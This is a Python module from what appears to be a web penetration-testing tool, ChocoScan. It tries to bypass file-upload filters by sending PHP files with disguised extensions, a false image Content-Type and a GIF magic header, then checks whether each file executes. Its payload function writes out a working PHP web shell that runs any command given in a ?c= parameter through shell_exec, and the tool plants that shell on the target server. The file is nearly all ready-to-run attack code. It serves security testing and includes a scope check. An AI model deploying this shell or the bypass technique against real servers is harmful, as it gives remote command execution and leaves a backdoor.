"""
Test de contournement d'upload (« chocoscan upload-probe ») : le serveur accepte-t-il un fichier
exécutable malgré son filtre (extension, Content-Type, en-tête de fichier) ?

Chaque variante dépose un script qui n'affiche qu'un jeton unique, rien d'autre. Un upload
« accepté » (200) ne suffit pas : ChocoScan devine ensuite où le fichier a pu atterrir et vérifie
que le jeton s'y lit vraiment — c'est la seule preuve que le code s'exécute, pas seulement qu'il
est stocké. Le script accepte un paramètre ?c= pour lancer une commande, mais rien ne part sans
toi : c'est à toi de l'ajouter ensuite dans le navigateur ou le Repeater.
"""

from __future__ import annotations

import json
import re
import secrets
import time
import urllib.error
import urllib.request
from urllib.parse import urljoin, urlsplit

from chocoscan.manualtests import send
from chocoscan.webtools import MAX_BODY, in_scope, load_workspace, opener, say

MARKER = "chocoscan"
# (nom de fichier, Content-Type envoyé, en-tête "magique" devant le code)
VARIANTS = [
    ("shell.php", "image/jpeg", b""),
    ("shell.pHp", "image/jpeg", b""),
    ("shell.php.jpg", "image/jpeg", b""),
    ("shell.jpg.php", "image/jpeg", b""),
    ("shell.phtml", "image/jpeg", b""),
    ("shell.phar", "application/octet-stream", b""),
    ("shell.php5", "image/jpeg", b""),
    ("shell.pht", "image/jpeg", b""),
    ("shell.php", "image/jpeg", b"GIF89a;"),
]
GUESS_DIRS = ("", "uploads/", "upload/", "files/", "media/", "images/", "assets/uploads/")
# Un nom de fichier que le serveur renvoie dans sa réponse (souvent le vrai chemin stocké)
NAME_RE = re.compile(r'(?:https?://[\w.\-]+(?::\d+)?)?[\w.\-/]*shell[\w.\-]*\.(?:php\w*|pht\w*|phar|jpg)', re.I)
_PATH_WORD = re.compile(r"[\w./:\-]+")


def told_names(resp_text: str) -> list[str]:
    """Les noms de fichier « shell » de la réponse. Cherchés mot par mot : sur toute la page, une image
    en base64 faisait tourner la recherche pendant des heures."""
    text = resp_text.replace("\\/", "/")                              # JSON de PHP : « \/uploads\/x »
    return [m for w in _PATH_WORD.findall(text) if len(w) <= 512 and "shell" in w.lower() for m in NAME_RE.findall(w)]


def token() -> str:
    return secrets.token_hex(4)


def payload(tok: str) -> bytes:
    """
    Un script qui affiche le jeton, et seulement lui, sauf si on lui donne ?c= ensuite. Le jeton y est en deux
    morceaux : un serveur qui montre le code source au lieu de l'exécuter n'affiche jamais le jeton entier.
    """
    return f'<?php echo "{MARKER}"."{tok}"; if(isset($_GET["c"])){{echo "|".shell_exec($_GET["c"]);}} ?>'.encode()


def multipart(field: str, filename: str, content_type: str, content: bytes,
             extra: dict[str, str]) -> tuple[bytes, str]:
    boundary = "ChocoScanBoundary" + secrets.token_hex(8)
    parts = []
    for k, v in extra.items():
        parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode())
    parts.append((f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
                  f'Content-Type: {content_type}\r\n\r\n').encode() + content + b"\r\n")
    parts.append(f'--{boundary}--\r\n'.encode())
    return b"".join(parts), f"multipart/form-data; boundary={boundary}"


def send_multipart(op, url: str, body: bytes, content_type: str, timeout: float = 15) -> dict:
    req = urllib.request.Request(url, data=body, method="POST", headers={"Content-Type": content_type})
    try:
        with op.open(req, timeout=timeout) as r:
            return {"status": r.status, "body": r.read(MAX_BODY)}
    except urllib.error.HTTPError as e:
        try:
            raw = e.read(MAX_BODY)
        except Exception:                      # noqa: BLE001
            raw = b""
        return {"status": e.code, "body": raw}
    except (urllib.error.URLError, OSError, ValueError) as e:
        return {"status": 0, "body": b"", "error": str(getattr(e, "reason", e))}


def guesses(page: str, upload_dir: str, resp_text: str, filename: str) -> list[str]:
    """Chemins probables du fichier déposé : celui deviné par l'opérateur d'abord, puis les usuels,
    avec chaque nom de fichier que la réponse du serveur a pu révéler."""
    told = told_names(resp_text)
    host = urlsplit(page).netloc
    # Chemin complet annoncé par le serveur : pris tel quel, jamais vers un autre hôte
    full = [u for u in (urljoin(page, n) for n in told if n.startswith(("/", "http"))) if urlsplit(u).netloc == host]
    names = list(dict.fromkeys([*(n for n in told if not n.startswith(("/", "http"))), filename]))
    dirs = list(dict.fromkeys(([upload_dir] if upload_dir else []) + list(GUESS_DIRS)))
    return list(dict.fromkeys([*full, *(urljoin(page, d + name) for name in names for d in dirs)]))[:16]


def probe(op, page: str, field: str, upload_dir: str, extra: dict[str, str], delay: float) -> list[dict]:
    hits, tried = [], False
    for filename, content_type, magic in VARIANTS:
        tok = token()
        body, ctype = multipart(field, filename, content_type, magic + payload(tok), extra)
        if tried:
            time.sleep(delay)
        tried = True
        up = send_multipart(op, page, body, ctype)
        if not (200 <= up["status"] < 300):
            continue
        text = up["body"].decode("utf-8", "replace")
        marker = f"{MARKER}{tok}"
        for url in guesses(page, upload_dir, text, filename):
            time.sleep(delay)
            r = send(op, "GET", url)
            if marker in r["body"][:MAX_BODY].decode("utf-8", "replace"):
                hits.append({"filename": filename, "content_type": content_type,
                            "magic": bool(magic), "url": url, "upload_status": up["status"]})
                break
    return hits


def cmd_upload_probe(args) -> None:
    ws, state = load_workspace(args.dir)
    if not in_scope(args.page, state):
        raise SystemExit(f"Hors scope : {args.page}")
    op = opener(args.header or "", insecure=args.insecure, state=state, delay=args.delay)
    extra = dict(x.split("=", 1) for x in args.fields.split("&") if "=" in x) if args.fields else {}
    say(f"{len(VARIANTS)} variante(s) sur le champ « {args.field} »"
        + (f", dossier {args.upload_dir}" if args.upload_dir else ""))
    hits = probe(op, args.page, args.field, args.upload_dir, extra, args.delay)
    with open(args.out, "w", encoding="utf-8") as out:
        for h in hits:
            out.write(json.dumps(h, ensure_ascii=False) + "\n")
            say(f"!! {h['filename']} ({h['content_type']}) exécuté : {h['url']}")
    if hits:
        say(f"Terminé : {len(hits)} variante(s) qui marchent")
    else:
        say("Aucune variante exécutée (upload refusé à chaque fois, ou le dossier n'est pas "
            "celui deviné : relance avec --upload-dir)")


def add_parsers(sub) -> None:
    p = sub.add_parser("upload-probe", help="Essaie de contourner un filtre d'upload de fichiers")
    p.add_argument("--dir", required=True)
    p.add_argument("-o", "--out", required=True)
    p.add_argument("-H", "--header", default="")
    p.add_argument("--page", required=True, help="URL du formulaire d'upload")
    p.add_argument("--field", default="file", help="nom du champ fichier du formulaire")
    p.add_argument("--upload-dir", default="", help="dossier probable des fichiers envoyés (ex. uploads/)")
    p.add_argument("--fields", default="", help="autres champs du formulaire (a=1&b=2)")
    p.add_argument("--delay", type=float, default=0.3)
    p.add_argument("-k", "--insecure", action="store_true")
    p.set_defaults(func=cmd_upload_probe)
